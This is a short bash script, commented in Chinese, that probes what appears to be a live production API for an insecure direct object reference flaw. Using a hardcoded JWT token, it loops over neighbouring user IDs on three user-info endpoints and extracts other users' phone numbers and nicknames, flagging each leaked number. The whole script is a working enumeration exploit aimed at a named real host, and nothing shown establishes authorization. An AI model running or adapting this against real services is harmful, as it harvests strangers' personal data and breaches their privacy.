#!/bin/bash
# 验证用户数据遍历泄露

API_BASE="https://jhapi.baimaojianghu.com"
TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJqaWFuZ2h1IiwiYXVkIjoiYXBwIiwiaWF0IjoxNzczMjE5MDY2LCJuYmYiOjE3NzMyMTkwNjYsImV4cCI6MTc3MzgyMzg2NiwidWlkIjo4ODg4fQ.jJHbt5uq3GPt4wa03JzhQKoEWkAlZGayN8Vrp-kssgY"

echo "=== 验证用户数据遍历泄露 ==="
echo ""

# 测试不同的接口
echo "[测试1] /index.php/index/user/profile?user_id=X"
echo "================================"

for uid in {8888..8892}; do
  echo ""
  echo "测试 UID: $uid"
  
  result=$(curl -s "$API_BASE/index.php/index/user/profile?user_id=$uid" \
    -H "token: $TOKEN")
  
  echo "响应:"
  echo "$result" | jq '.'
  
  if echo "$result" | jq -e '.code == 0' >/dev/null 2>&1; then
    phone=$(echo "$result" | jq -r '.data.phone // "null"')
    nickname=$(echo "$result" | jq -r '.data.nickname // "null"')
    
    echo ""
    echo "结果:"
    echo "  手机号: $phone"
    echo "  昵称: $nickname"
    
    if [[ "$phone" != "null" ]] && [[ "$phone" != "" ]]; then
      echo "  🚨 泄露了手机号！"
    fi
  fi
done

echo ""
echo ""
echo "[测试2] /index.php/index/user/detail?id=X"
echo "================================"

for uid in {8888..8892}; do
  echo ""
  echo "测试 UID: $uid"
  
  result=$(curl -s "$API_BASE/index.php/index/user/detail?id=$uid" \
    -H "token: $TOKEN")
  
  if echo "$result" | jq -e '.code == 0' >/dev/null 2>&1; then
    echo "响应:"
    echo "$result" | jq '.'
  else
    echo "✗ 接口不存在或失败"
  fi
done

echo ""
echo ""
echo "[测试3] /index.php/index/user/info?uid=X"
echo "================================"

for uid in {8888..8892}; do
  echo ""
  echo "测试 UID: $uid"
  
  result=$(curl -s "$API_BASE/index.php/index/user/info?uid=$uid" \
    -H "token: $TOKEN")
  
  if echo "$result" | jq -e '.code == 0' >/dev/null 2>&1; then
    echo "响应:"
    echo "$result" | jq '.'
  else
    echo "✗ 接口不存在或失败"
  fi
done

echo ""
echo ""
echo "=== 验证完成 ==="
